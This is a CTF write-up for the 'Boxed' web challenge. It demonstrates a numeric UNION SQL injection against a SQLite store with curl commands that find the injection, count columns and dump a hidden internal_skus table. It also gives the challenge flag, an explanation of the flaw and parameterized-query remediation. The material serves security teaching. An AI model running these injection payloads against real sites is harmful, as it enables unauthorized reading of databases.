---
title: "HackTheWeb CTF 2026: Boxed (Web, SQLi)"
description: "A numeric UNION injection reaching a hidden internal_skus table."
date: 2026-12-10 16:40:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, sqli, union, sqlite]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / SQL injection (UNION, SQLite) |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{a788afaaf5241d299b813cde8045567a}` |
| **Solved By** | **0xR3v3ng3r** |

---

![Boxed: overview](/assets/img/posts/hacktheweb/hacktheweb-boxed-01-brief.svg){: .shadow .rounded-10 }


### SQL injection (numeric, UNION) and a hidden table

**Overview.** Boxed is the "Guildhall Games" online store. Each game has a product page loaded by an article number in the URL. Briefing: *"That lookup trusts the number more than it should. Find what they haven't announced yet."* The parameter is injectable and there is an unpublished product to find.

**Reconnaissance.** The home page lists 10 products via `/game.php?id=1` to `/game.php?id=10`. Beyond 10, the page shows "We couldn't find that game." Plain enumeration reveals no hidden product, so the lead is injection.

**Detecting the injection.** I test the behavior of the `id` parameter:

```bash
g(){ curl -s -G "$BASE/game.php" --data-urlencode "id=$1" | grep -oE '<h1[^>]*>[^<]*' | head -1; }
g "1"            # Brass: Birmingham
g "2-1"          # Brass: Birmingham   <-- 2-1 is evaluated in SQL => 1
g "0 OR 1=1"     # Brass: Birmingham   <-- returns the first row
g "1 AND 1=2"    # (empty)             <-- false condition => no row
```

`2-1` returns product #1 and `0 OR 1=1` returns a row: the parameter is injected **in a numeric SQL context**. The public list shows only 10 products because the query probably filters on `published = 1`; I neutralize that filter by commenting out the rest of the query with `-- -`.

**Mapping.** Number of columns via `ORDER BY`:

```bash
for n in 5 6 7 8; do
  echo -n "ORDER BY $n: "; curl -s -G "$BASE/game.php" --data-urlencode "id=1 ORDER BY $n-- -" \
    | grep -c "Brass"
done
# 7 -> 1 (OK), 8 -> 0 (error)  => 7 columns
```

Column 2 is reflected in the `<h1>`. I list the tables (SQLite database):

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'),3,4,5,6,7-- -" \
 | grep -oE '>[a-z_,]{4,}<'
# >games,internal_skus<
```

The **`internal_skus`** table is "what they haven't announced yet." Its schema:

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT sql FROM sqlite_master WHERE name='internal_skus'),3,4,5,6,7-- -" \
 | grep -oE '<h1[^>]*>.*</h1>'
# CREATE TABLE internal_skus ( id INTEGER PRIMARY KEY, codename TEXT, sku TEXT )
```

**Exploitation.** I exfiltrate the contents:

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT group_concat(codename||'='||sku,' | ') FROM internal_skus),3,4,5,6,7-- -" \
 | grep -oE 'WEBVERSE\{[^}]*\}'
# vendor-portal-key=WEBVERSE{...}
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only, in the master exploit).

**Flag:** `WEBVERSE{a788afaaf5241d299b813cde8045567a}`

**The logic behind the flaw.** The code builds its query by string concatenation, something like `"SELECT ... FROM games WHERE id = " + request.args["id"] + " AND published = 1"`. Because the value is neither cast to an integer nor bound as a parameter, the attacker controls part of the SQL syntax: they can add `UNION SELECT` to read any table and `-- -` to drop the `published` filter. Hiding a product behind a simple `published` boolean and a side table protects nothing: once an injection exists, the entire database is readable, including tables never meant to be exposed to the client (here the internal SKUs).

**Remediation.** Always use **parameterized queries**: `cur.execute("SELECT ... FROM games WHERE id = ? AND published = 1", (id,))`, casting `id` to an integer first and rejecting any non-numeric value. Data must never be concatenated into the SQL string, not even a "simple" identifier. As defense in depth: give the application account minimal rights (read-only, and certainly no access to internal tables from the same role), apply least privilege on the schema, and do not rely on a tamperable `published` flag as the sole confidentiality barrier.


![Boxed: exploit run](/assets/img/posts/hacktheweb/hacktheweb-boxed-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
